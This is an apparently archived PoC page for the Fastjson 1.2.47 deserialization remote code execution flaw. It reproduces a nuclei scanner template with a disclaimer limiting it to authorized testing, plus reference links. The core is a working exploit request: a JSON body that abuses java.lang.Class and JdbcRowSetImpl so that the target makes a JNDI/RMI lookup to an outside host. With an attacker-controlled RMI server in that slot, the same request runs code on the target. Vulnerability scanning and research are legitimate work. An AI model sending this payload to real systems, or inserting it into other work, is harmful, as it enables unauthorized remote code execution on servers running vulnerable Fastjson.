---
title: 'fastjson-1-2-47-rce: Fastjson 1.2.47 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-47-rce.yaml
biupoc_url: https://poc.biu.life/ti/2UHtYqHmHDSTjWZD6GVpXvhMCdGT5NitVB62ca7VI85YoZ00pSePApIssHwgcmWMlkGI3sbkMhm66kaI9ZSTz_R1VDHaJcib86xev4wyKw
references:
- https://github.com/vulhub/vulhub/blob/master/fastjson/1.2.47-rce/README.md
- https://github.com/jas502n/fastjson-RCE
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://github.com/firstC99/fastjson-1.2.47-RCE
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://blog.csdn.net/wutiangui/article/details/134259594
- https://nsfocusglobal.com/fastjson-1-2-60-and-earlier-remote-code-execution-vulnerability-threat-alert/
- https://vulhub.org/#/environments/fastjson/1.2.47-rce/
- https://github.com/ianxtianxt/Fastjson-1.2.47-rce
---

# fastjson-1-2-47-rce: Fastjson 1.2.47 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2UHtYqHmHDSTjWZD6GVpXvhMCdGT5NitVB62ca7VI85YoZ00pSePApIssHwgcmWMlkGI3sbkMhm66kaI9ZSTz_R1VDHaJcib86xev4wyKw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fastjson 1.2.47 is susceptible to a deserialization remote code execution vulnerability.

## PoC

```yaml
id: fastjson-1-2-47-rce

info:
  name: Fastjson 1.2.47 - Remote Code Execution
  author: zh
  severity: critical
  description: Fastjson 1.2.47 is susceptible to a deserialization remote code execution vulnerability.
  reference:
    - https://github.com/vulhub/vulhub/tree/master/fastjson/1.2.47-rce
    - https://www.freebuf.com/vuls/208339.html
    - https://cert.360.cn/warning/detail?id=7240aeab581c6dc2c9c5350756079955
    - https://github.com/wyzxxz/fastjson_rce_tool
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: rce,deserialization,oast,vulhub,fastjson,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
            "a":{
                "@type":"java.lang.Class",
                "val":"com.sun.rowset.JdbcRowSetImpl"
            },
            "b":{
                "@type":"com.sun.rowset.JdbcRowSetImpl",
                "dataSourceName":"rmi://{{interactsh-url}}/Exploit",
                "autoCommit":true
            }
        }

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms DNS Interaction
        words:
          - "dns"

      - type: word
        condition: and
        words:
          - "Bad Request"
          - "400"
# digest: 4b0a00483046022100b4199026d0ce0a5bc067b7bb1ca2e3dc079f653a3a476a505fcb89e1692e1b91022100e6b6b5493cacfe45734c59b9c11455454d2f7a5689b9cf1842116a79b88e894b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastjson-1-2-47-rce-fastjson-1-2-47-remote-code-execution.yaml`](../../pocs/2025/2025_fastjson-1-2-47-rce-fastjson-1-2-47-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-47-rce.yaml
- https://github.com/vulhub/vulhub/blob/master/fastjson/1.2.47-rce/README.md
- https://github.com/jas502n/fastjson-RCE
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://github.com/firstC99/fastjson-1.2.47-RCE
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://blog.csdn.net/wutiangui/article/details/134259594
- https://nsfocusglobal.com/fastjson-1-2-60-and-earlier-remote-code-execution-vulnerability-threat-alert/
- https://vulhub.org/#/environments/fastjson/1.2.47-rce/
- https://github.com/ianxtianxt/Fastjson-1.2.47-rce
